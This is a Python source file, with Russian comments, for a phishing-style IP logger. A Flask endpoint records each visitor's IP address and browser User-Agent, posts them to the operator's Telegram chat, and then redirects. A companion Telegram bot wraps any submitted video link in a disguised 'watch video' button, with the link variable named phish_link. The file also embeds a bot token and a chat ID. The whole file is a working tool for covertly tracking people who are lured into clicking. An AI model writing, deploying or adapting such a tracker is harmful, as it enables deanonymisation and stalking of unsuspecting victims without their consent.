import os
import threading
import urllib.parse
import requests
from flask import Flask, request, redirect
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import Application, CommandHandler, MessageHandler, filters, ContextTypes

# --- НАСТРОЙКИ ---
BOT_TOKEN = "AAGft4ObmnzSJnLMbJzYF0eZfpNn2B_Hgv4"
YOUR_CHAT_ID = "8200262669"
# Ссылку на сервер пока оставь как есть, мы поменяем её позже
SERVER_URL = "https://твой-сайт.onrender.com" 

# --- ВЕБ-СЕРВЕР (FLASK) ---
app = Flask(__name__)

@app.route('/r')
def redirect_endpoint():
    target_url = request.args.get('u', 'https://tiktok.com')
    ip = request.headers.get('X-Forwarded-For', request.remote_addr)
    ua = request.headers.get('User-Agent', 'Unknown')

    msg = f"🎯 Клик!\n🌐 IP: {ip}\n📱 UA: {ua}"
    try:
        requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage", 
                      json={"chat_id": YOUR_CHAT_ID, "text": msg})
    except Exception as e:
        print(f"TG Error: {e}")

    return redirect(target_url)

def run_flask():
    app.run(host='0.0.0.0', port=8080)

# --- ТЕЛЕГРАМ БОТ ---
async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await update.message.reply_text("Кидай ссылку на видео, я сделаю замаскированную.")

async def handle_link(update: Update, context: ContextTypes.DEFAULT_TYPE):
    text = update.message.text.strip()
    if not text.startswith("http"):
        await update.message.reply_text("Это не ссылка.")
        return
    
    encoded = urllib.parse.quote(text)
    phish_link = f"{SERVER_URL}/r?u={encoded}"
    
    kb = InlineKeyboardMarkup([[InlineKeyboardButton("▶️ Смотреть видео", url=phish_link)]])
    await update.message.reply_text("Вот твоя ссылка:", reply_markup=kb)

if __name__ == '__main__':
    threading.Thread(target=run_flask, daemon=True).start()
    
    bot_app = Application.builder().token(BOT_TOKEN).build()
    bot_app.add_handler(CommandHandler("start", start))
    bot_app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_link))
    bot_app.run_polling()